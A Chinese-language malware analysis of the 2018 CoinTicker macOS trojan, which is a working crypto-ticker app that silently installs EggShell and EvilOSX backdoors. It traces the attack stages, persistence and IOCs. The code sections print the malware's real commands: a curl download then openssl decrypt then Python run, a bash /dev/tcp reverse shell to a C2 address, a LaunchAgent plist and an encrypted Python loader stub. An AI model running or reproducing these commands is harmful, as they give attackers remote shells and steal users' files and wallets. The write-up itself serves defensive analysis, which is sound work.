# [事件] CoinTicker加密货币行情状态栏工具提供正常看盘界面掩护无特权静默双装EggShell与EvilOSX后门案

* **攻击类型**：macOS 伪装合法实用工具木马化投递（零管理员权限弹窗掩护 + 后台 `curl`/`openssl` 解密静默双植开源后门与持久化驻留）
* **活跃时间与地区**：仿冒分发域名注册于2018年7月13日；Malwarebytes（Thomas Reed，经论坛贡献者 `1vladimir` 报送线索）于2018年10月首次披露；Check Point（Ofer Caspi `@shablolForce`）于2019年收录分析（此时 GitHub 托管载荷账号及内容已下线）；波及全球 macOS 加密货币投资者
* **涉事软件与样本**：伪装应用 `CoinTicker`（恶意家族 `OSX.EvilEgg` / `CoinTicker`）；仿冒分发域名 `coin-sticker.com`；外部载荷仓库 `https://github.com/youarenick/newProject/raw/master/info.enc` 与 `https://github.com/youarenick/newProject/raw/master/mac`；双开源远控组件为定制编译版 `EggShell`（落盘 `/private/tmp/espl`）与 GitHub 用户 `Marten4n6` 开发的 `EvilOSX` v4.1.1（`bot.py` 定制版，落盘 `~/Library/Containers/.UpQZdhkKfCdSYxg/plQqVfeJvGo` / 随机目录）；持久化用户代理 `~/Library/LaunchAgents/.espl.plist`（Label `com.apple.espl`）与 `~/Library/LaunchAgents/com.apple.EOFHXpQvqhr.plist`（随机名）；临时文件 `/private/tmp/.info.enc`、`/private/tmp/.info.py`、`/private/tmp/.server.sh`；C2 基础设施 `94.156.189.77:2280`（解析域名 `seednode3.parsicoin.net`）与 `185.206.144.226:1339`；样本哈希 `CoinTicker.zip` SHA-256 `f4f45e16dd276b948dedd8a5f8d55c9e1e60884b9fe00143cb092eed693cddc4`、`espl` SHA-256 `efb5b32f87bfd6089912073cb33850c58640d59cb52d8c63853d97b4771bc490`，Check Point 另记录样本 SHA-1 `a93b7d87c66506a2bc7e52b57e8900c5d445d827`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：仿冒拼写域名分发伪装看盘工具

* **行为序列与强迫交互**：
  1. 攻击者于2018年7月13日注册与目标应用名称拼写相近的仿冒域名 `coin-sticker.com`（相较 `CoinTicker` 多出字母 `s`），包装提供一款面向 macOS 加密货币持有者的菜单栏实时行情查看工具 `CoinTicker.zip`。
  2. Malwarebytes 研判指出该应用并非合法软件站点遭供应链入侵篡改，而是自始即专为投递恶意代码打造的诱饵程序。
* **真实诱骗原话 / 界面文案**：原文未披露分发网页的具体宣传话术。

#### 阶段 2：提供完整正常菜单栏看盘界面并全程规避提权弹窗

* **行为序列与强迫交互**：
  1. 受害者下载运行 `CoinTicker` 后，应用在 macOS 顶部系统菜单栏右侧正常显示比特币图标，点击可展开菜单查看实时比特币价格与刷新时间戳。
  2. 应用还提供完整的 `Preferences` 设置面板，允许用户自由勾选监控多种加密货币（包括 Bitcoin、Ethereum、Ethereum Classic、Ripple、Stratis、DigiByte、Siacoin、Monero、Zcash、Litecoin、Dash、Stellar、NEM、Steem 等）以及切换各大交易平台行情源（Korbit、Bithumb、Coinone、Poloniex、Bittrex、Gdax、Kraken、Bitfinex、Bitstamp、Coincheck、Bitflyer、Okcoin）。
  3. 整个启动与运行过程中，`CoinTicker` **完全不弹出任何请求 root 或管理员密码的授权窗口**，所有恶意载荷均在普通登录用户权限下静默触发，令受害者毫无察觉。
* **真实诱骗原话 / 界面文案**：

> **【CoinTicker 菜单栏下拉菜单界面文案（实景截图提取）】**
> * `"About CoinTicker"`（关于 CoinTicker）
> * `"BTC (Bitcoin)"`（BTC（比特币））
> * `"Refresh : 2018.10.28 17:56:16"`（刷新：2018.10.28 17:56:16）
> * `"Preferences"`（偏好设置）
> * `"Quit"`（退出）
>
> **【CoinTicker 偏好设置窗口界面文案（实景截图提取）】**
> * `"Preferences"` — `"General"` / `"Appearance"` / `"Coins/Markets"` / `"Notification"`（偏好设置 — 通用 / 外观 / 币种与市场 / 通知）
> * `"Enabled coins"` / `"Enabled markets"` / `"Check for update"`（已启用币种 / 已启用市场 / 检查更新）

![阶段 2 实景（报告原图）：macOS 顶部菜单栏中正常运行的 CoinTicker 下拉菜单与实时比特币行情项](../../assets/report_screenshots/p1_perm/www-malwarebytes-com-6afdda4271_28d91cdc.png)

![阶段 2 实景（报告原图）：CoinTicker 偏好设置面板展示支持勾选的多币种与交易所列表以麻痹用户](../../assets/report_screenshots/p1_perm/www-malwarebytes-com-6afdda4271_85b09f6a.png)

#### 阶段 3：后台静默拉取解密隐藏脚本并双植 EggShell 与 EvilOSX 后门

* **行为序列与强迫交互**：
  1. `CoinTicker` 启动瞬间即在后台静默执行一条 Shell 命令，通过 `curl -k -L` 从 GitHub 用户 `youarenick` 的 `newProject` 仓库下载加密文件 `info.enc` 保存为隐藏文件 `/private/tmp/.info.enc`，随后使用硬编码口令 `111111qq` 调用 `openssl enc -aes-256-cbc -d` 将其解密为隐藏 Python 脚本 `/private/tmp/.info.py` 并直接运行。
  2. `.info.py` 首先执行 `nohup bash &> /dev/tcp/94.156.189.77/2280 0>&1` 向 C2 服务器 `94.156.189.77:2280`（域名 `seednode3.parsicoin.net`）建立反向 Shell 连接；接着从同一 GitHub 仓库下载定制编译版 `EggShell` Mach-O 二进制至 `/tmp/espl`；最后创建并执行 `/tmp/.server.sh` 同样建立反向 Shell。
  3. 与此同时，恶意软件在用户沙箱容器目录创建随机命名的隐藏子目录（实测观察到 `~/Library/Containers/.UpQZdhkKfCdSYxg/plQqVfeJvGo`），在其中写入经 OpenSSL AES-256-CBC 加密混淆的 Python 启动器：脚本运行时利用当前用户名与本机 MAC 地址（`getpass.getuser() + "-" + str(uuid.getnode())`）十六进制拼接作为解密密钥，在内存中还原并执行基于 `Marten4n6` 开源项目定制的 `EvilOSX` v4.1.1 后门（`bot.py`），回连 `185.206.144.226:1339`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段为无界面提示的后台静默执行）。

#### 阶段 4：隐藏 LaunchAgent 持久化驻留与高频拉起后门进程

* **行为序列与强迫交互**：
  1. 为确保系统重启或进程退出后维持控制权，木马在普通用户目录下写入两个用户级 LaunchAgent 并通过 `launchctl load` 加载（全程无需 root 权限）：
     - `~/Library/LaunchAgents/.espl.plist`（以点号开头在 Finder 中默认隐藏，Label 为 `com.apple.espl`，设置 `RunAtLoad` 与 `StartInterval` 为 `90` 秒），每隔 90 秒周期性重复执行 `curl` 拉取、`openssl` 解密并运行 `.info.py`，导致活动监视器中同时残留并堆积大量名为 `espl` 的后台进程。
     - `~/Library/LaunchAgents/com.apple.EOFHXpQvqhr.plist`（随机命名 plist），用于持久化守护 `EvilOSX` 定制版 `bot.py` 进程。
  2. 借助 `EggShell` 与 `EvilOSX` 这两款通用型远控后门，攻击者可在普通用户权限下长期窃取受害者本地文件、浏览器凭证与加密货币钱包资产。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 4 实景（报告原图）：macOS 活动监视器显示由 .espl.plist 每 90 秒周期触发并不断堆积的多个 espl 后门进程](../../assets/report_screenshots/p1_perm/www-malwarebytes-com-6afdda4271_6a8f687d.png)

---

### 真实样本静态逆向与代码对抗特征

* **EggShell 一阶段下载与解密执行指令**：
  ```bash
  nohup curl -k -L -o /tmp/.info.enc https://github.com/youarenick/newProject/raw/master/info.enc; openssl enc -aes-256-cbc -d -in /tmp/.info.enc -out /tmp/.info.py -k 111111qq; python /tmp/.info.py
  ```
* **`.info.py` 反向 Shell 与 EggShell 二进制下载指令**：
  ```bash
  nohup bash &> /dev/tcp/94.156.189.77/2280 0>&1
  curl -k -L -o /tmp/espl https://github.com/youarenick/newProject/raw/master/mac
  ```
  及落地脚本 `/tmp/.server.sh`：
  ```bash
  #! /bin/bash
  nohup bash &> /dev/tcp/94.156.189.77/2280 0>&1
  ```
* **隐藏持久化配置 `~/Library/LaunchAgents/.espl.plist` 关键键值**：
  * `AbandonProcessGroup`、`Label`: `com.apple.espl`、`RunAtLoad`、`StartInterval`: `90`
  * `ProgramArguments`: `sh -c "nohup curl -k -L -o /tmp/.info.enc https://github.com/youarenick/newProject/raw/master/info.enc; openssl enc -aes-256-cbc -d -in /tmp/.info.enc -out /tmp/.info.py -k 111111qq; python /tmp/.info.py"`
* **EvilOSX（`~/Library/Containers/.UpQZdhkKfCdSYxg/plQqVfeJvGo`）宿主绑定解密桩**：
  ```python
  #!/usr/bin/env python
  # -*- coding: utf-8 -*-
  import os
  import getpass
  import uuid
  def get_uid(): return "".join(x.encode("hex") for x in (getpass.getuser() + "-" + str(uuid.getnode())))
  exec("".join(os.popen("echo 'U2FsdGVkX19GsbCj4lq2hzo27vqseHTtKbNTx9 ... TjO1GlH1+7cP7pDYa8ykBquk4WhU0/UqE' | openssl aes-256-cbc -A -d -a -k %s -md md5" % get_uid()).readlines()))
  ```
  解密后暴露 EvilOSX `bot.py` 源码头（`__author__ = "Marten4n6"`, `__license__ = "GPLv3"`, `__version__ = "4.1.1"`），并被修改为连接 `185.206.144.226:1339`。
* **IOC 汇总**：
  * 创建文件：`/private/tmp/.info.enc`、`/private/tmp/.info.py`、`/private/tmp/.server.sh`、`/private/tmp/espl`、`~/Library/LaunchAgents/.espl.plist`、`~/Library/LaunchAgents/com.apple.[random string].plist`（实测 `com.apple.EOFHXpQvqhr.plist`）、`~/Library/Containers/.[random string]/[random string]`（实测 `.UpQZdhkKfCdSYxg/plQqVfeJvGo`）
  * 网络连接：`94.156.189.77:2280`（`seednode3.parsicoin.net`）、`185.206.144.226:1339`
  * 样本哈希：`CoinTicker.zip` SHA-256 `f4f45e16dd276b948dedd8a5f8d55c9e1e60884b9fe00143cb092eed693cddc4`；`espl` SHA-256 `efb5b32f87bfd6089912073cb33850c58640d59cb52d8c63853d97b4771bc490`；Check Point 记录样本 SHA-1 `a93b7d87c66506a2bc7e52b57e8900c5d445d827`

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Mac Cryptocurrency Ticker App CoinTicker Installs EggShell and EvilOSX Backdoors - Malwarebytes](https://www.malwarebytes.com/blog/news/2018/10/mac-cryptocurrency-ticker-app-installs-backdoors)
  * [CoinTicker (EvilEgg) Analysis - Check Point macOS Malware Encyclopedia](https://macos.checkpoint.com/families/CoinTicker)
